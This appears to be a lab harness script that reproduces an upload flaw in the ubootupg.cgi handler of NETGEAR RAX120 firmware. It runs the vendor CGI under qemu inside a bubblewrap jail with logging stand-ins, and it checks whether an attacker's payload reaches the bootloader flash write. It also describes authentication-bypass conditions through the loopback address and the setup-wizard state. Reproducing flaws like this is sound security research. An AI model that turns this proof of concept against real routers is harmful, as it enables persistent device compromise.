#!/bin/bash
# Level-2 (qemu-user) reproduction of the ubootupg.cgi flaw in NETGEAR RAX120 V1.0.0.84.
#
#   usage: run_l2_ubootupg.sh <extracted_rootfs> <out_dir> [remote_addr] [--session]
#
# Runs the vendor /usr/sbin/net-cgi (aarch64, musl) unmodified under qemu-aarch64 as the CGI
# behind lighttpd, feeding it the multipart POST for /ubootupg.cgi on stdin.  The firmware's
# busybox, `mtd` and `part_dev` are covered by a static stand-in (xh.c) that only logs what
# the firmware asks for, and a fake `datalib` (the vendor config daemon, UDP 127.0.0.1:2313)
# answers config_get() with the values written to <out_dir>/datalib.conf below.  Everything
# runs in a bubblewrap jail with its own PID/network namespaces and no /proc mounted, so
# nothing can reach a real flash device or reboot the server.
#
#   remote_addr   REMOTE_ADDR of the emulated client (default 192.168.1.100)
#   HIJACK_PROCESS   environment override of the router state for the fake config daemon
#                    (3 = admin password set, the normal state; 1 = setup wizard not finished)
#   --session     experimental: also seed the /tmp/AUTH_* files that net-cgi writes after an
#                 admin login and send Basic credentials.  net-cgi still answers 401 in this
#                 lab, because its session check (0x4108f0) additionally compares the client's
#                 IPv6 neighbour entry, which the jail does not provide.  The password check
#                 behind the login is therefore not emulated; use remote_addr 127.0.0.1 to
#                 reach the handler through net-cgi's own loopback rule, or HIJACK_PROCESS=1.
set -u
ROOTFS=$(realpath "${1:?rootfs}")
OUT=$(realpath -m "${2:?out dir}")
REMOTE="${3:-192.168.1.100}"
SESSION=0
[ "${4:-}" = "--session" ] && SESSION=1
HERE=$(cd "$(dirname "$0")" && pwd)
mkdir -p "$OUT"
XH="$HERE/xh"
if [ ! -x "$XH" ] || [ "$HERE/xh.c" -nt "$XH" ]; then
	gcc -static -O1 -o "$XH" "$HERE/xh.c" 2>/dev/null || exit 1
fi

python3 -I "$HERE/../make_request.py" "$OUT"
LEN=$(stat -c %s "$OUT/request.body")
: > "$OUT/xh_exec.log"
: > "$OUT/if_inet6"; : > "$OUT/lang_file"; : > "$OUT/dev_console.log"
rm -f "$OUT/http_response.txt" "$OUT/qemu_strace.log" "$OUT/mtd0.written.bin"
# Emulated router state, as the vendor daemons would present it on a configured RAX120:
MAC=02:b1:02:30:00:64
printf 'IP address       HW type     Flags       HW address            Mask     Device\n%s    0x1         0x2         %s     *        br0\n' "$REMOTE" "$MAC" > "$OUT/arp"
# hijack_process=3 is the normal "admin password set" state (etc/init.d/done sets it once the
# setup wizard is complete), i.e. the credential check in net-cgi is active.
cat > "$OUT/datalib.conf" <<CONF
hijack_process=${HIJACK_PROCESS:-3}
dns_hijack=0
http_username=admin
http_passwd=admin
lan_ipaddr=192.168.1.1
lan_netmask=255.255.255.0
CONF
# Files of a live admin session (written by net-cgi's login code at 0x40fe28/0x411264).
printf '\001\000\000\000' > "$OUT/AUTH_no_need_auth"		# int32 1
printf '%s' "$REMOTE" > "$OUT/AUTH_login_ip"
printf '%s' "$MAC" > "$OUT/AUTH_login_mac"
printf '%s' "$MAC" > "$OUT/AUTH_login_dev"
printf '%s' "$(date +%s)" > "$OUT/AUTH_login_time"
SEED=()
if [ "$SESSION" = 1 ]; then
	SEED=(--ro-bind "$OUT/AUTH_no_need_auth" /tmp/AUTH_no_need_auth --ro-bind "$OUT/AUTH_login_ip" /tmp/AUTH_login_ip
		--ro-bind "$OUT/AUTH_login_mac" /tmp/AUTH_login_mac --ro-bind "$OUT/AUTH_login_dev" /tmp/AUTH_login_dev
		--ro-bind "$OUT/AUTH_login_time" /tmp/AUTH_login_time)
fi
SETENV=(--setenv GATEWAY_INTERFACE CGI/1.1 --setenv SERVER_SOFTWARE lighttpd/1.4.45 --setenv SERVER_NAME 192.168.1.1
	--setenv REQUEST_METHOD POST --setenv CONTENT_TYPE 'multipart/form-data; boundary=----B10-20PoCBoundary'
	--setenv CONTENT_LENGTH "$LEN" --setenv SCRIPT_FILENAME /www/ubootupg.cgi --setenv SCRIPT_NAME /ubootupg.cgi
	--setenv REQUEST_URI /ubootupg.cgi --setenv DOCUMENT_ROOT /www
	--setenv REMOTE_ADDR "$REMOTE" --setenv REMOTE_PORT 49152 --setenv SERVER_ADDR 192.168.1.1 --setenv SERVER_PORT 80
	--setenv SERVER_PROTOCOL HTTP/1.1 --setenv HTTP_HOST 192.168.1.1 --setenv HTTP_USER_AGENT poc
	--setenv PATH /bin:/sbin:/usr/sbin --setenv HOME /tmp --setenv LANG C)
[ "$SESSION" = 1 ] && SETENV+=(--setenv HTTP_AUTHORIZATION "Basic $(printf '%s' admin:admin | base64 -w0)")
# No Cookie header and no "timestamp=" form field are ever sent.

# Pass the CGI environment as a clean environment (only these variables) to the jail.
CGIENV=("QUERY_STRING="); i=0
while [ $i -lt ${#SETENV[@]} ]; do CGIENV+=("${SETENV[$((i + 1))]}=${SETENV[$((i + 2))]}"); i=$((i + 3)); done
# CGI environment exactly as lighttpd 1.4.45 (cgi.assign "" => "/usr/sbin/net-cgi") passes it.
timeout 150 env -i "${CGIENV[@]}" bwrap \
	--unshare-user --unshare-pid --unshare-net --unshare-ipc --unshare-uts \
	--die-with-parent --new-session --uid 0 --gid 0 \
	--ro-bind "$ROOTFS" / \
	--ro-bind "$XH" /bin/busybox --ro-bind "$XH" /sbin/mtd --ro-bind "$XH" /usr/sbin/part_dev \
	--tmpfs /proc --dir /proc/net --ro-bind "$OUT/if_inet6" /proc/net/if_inet6 --ro-bind "$OUT/arp" /proc/net/arp \
	--tmpfs /tmp --ro-bind "$OUT/lang_file" /tmp/lang_file "${SEED[@]}" \
	--dev /dev --ro-bind "$OUT/dev_console.log" /dev/console \
	--tmpfs /opt --bind "$OUT" /opt/out --ro-bind "$XH" /opt/datalib --ro-bind /usr/bin/qemu-aarch64 /opt/qemu \
	--chdir / \
	-- /bin/sh -c "/opt/datalib /opt/out/datalib.conf; /opt/qemu -L / -strace /usr/sbin/net-cgi < /opt/out/request.body > /opt/out/http_response.txt 2> /opt/out/qemu_strace.log; /bin/sleep 8"
echo "bwrap exit status: $?"
echo "---- commands the firmware ran through the stand-ins (xh_exec.log)"
grep -a -E 'sh -c|applet|finished with exit status [^0]|SET ' "$OUT/xh_exec.log" | grep -a -v -E 'part_dev|language|ipv6|/opt/datalib|"/opt/qemu"|echo' | cut -c1-200
echo "---- HTTP response (http_response.txt, $(stat -c %s "$OUT/http_response.txt" 2>/dev/null) bytes)"
head -c 330 "$OUT/http_response.txt" 2>/dev/null; echo
if [ -f "$OUT/mtd0.written.bin" ]; then
	echo "---- data the firmware handed to 'mtd write ... /dev/mtd/0' (out/mtd0.written.bin)"
	stat -c 'size=%s bytes' "$OUT/mtd0.written.bin"; sha256sum "$OUT/mtd0.written.bin" | cut -c1-80
	head -c 110 "$OUT/mtd0.written.bin" | tr -c '[:print:]\n' '.'; echo
	cmp "$OUT/payload.bin" "$OUT/mtd0.written.bin" && echo "(byte-identical to the attacker payload payload.bin)"
fi
